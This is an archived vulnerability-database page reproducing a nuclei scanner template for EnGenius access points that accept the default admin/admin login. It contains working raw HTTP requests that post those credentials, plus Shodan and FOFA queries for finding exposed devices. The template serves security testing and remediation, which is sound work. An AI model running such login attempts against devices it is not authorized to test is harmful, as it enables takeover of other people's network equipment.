---
title: 'engenius-default-login: EnGenius Wireless Access Point - Default Login'
cve: ''
severity: 高危
type: ''
vendor: engenius
product: wireless_access_point
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/engenius/engenius-default-login.yaml
biupoc_url: https://poc.biu.life/ti/CGdKXPp4ty9jzVX27YgoTjuEiemFrDDNB9J5Hz2ULsLQa63lxlU-hiPycrR-vgbq7XkcRUjI40PefytTjoqqSITgO6hWvh2PBZxhwUGiPX4ORw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/engenius/engenius-default-login.yaml
---

# engenius-default-login: EnGenius Wireless Access Point - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CGdKXPp4ty9jzVX27YgoTjuEiemFrDDNB9J5Hz2ULsLQa63lxlU-hiPycrR-vgbq7XkcRUjI40PefytTjoqqSITgO6hWvh2PBZxhwUGiPX4ORw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wireless_access_point
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

EnGenius wireless access points accept the default admin/admin credentials when the administrator password has not been changed.

## PoC

```yaml
id: engenius-default-login

info:
  name: EnGenius Wireless Access Point - Default Login
  author: mr-pmillz
  severity: high
  description: |
    EnGenius wireless access points accept the default admin/admin credentials when the administrator password has not been changed.
  impact: |
    An attacker can access the management interface and modify wireless network and device settings.
  remediation: |
    Set a unique administrator password and limit access to the management interface to trusted administrative hosts.
  reference:
    - https://doctorengenius.engeniustech.com/en/articles/6708892-what-is-the-default-ip-username-and-password-for-engenius-devices
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 2
    shodan-query: 'http.html:"EnGenius"'
    fofa-query: 'body="EnGenius"'
    vendor: engenius
    product: wireless_access_point
  tags: default-login,engenius,wireless

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /cgi-bin/luci HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body
        words:
          - EnGenius
        internal: true

  - raw:
      - |
        POST /cgi-bin/luci HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        page=login&username={{username}}&password={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - '(?im)^Set-Cookie:\s*sysauth=[^;\s]+'

      - type: regex
        part: header
        regex:
          - '(?im)^Location:\s*/cgi-bin/luci/;stok=[a-f0-9]+'

      - type: status
        status:
          - 302
# digest: 4a0a004730450221008026842e9e102ba0c6350da1763f26562ba77c5c92b37b31ef745bbec0b29166022055eef34df02d0c55de8a34c509b5ae45d0791cdfaa35b629d028377f6d113327:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_engenius-default-login-engenius-wireless-access-point-default-login.yaml`](../../pocs/2026/2026_engenius-default-login-engenius-wireless-access-point-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/engenius/engenius-default-login.yaml
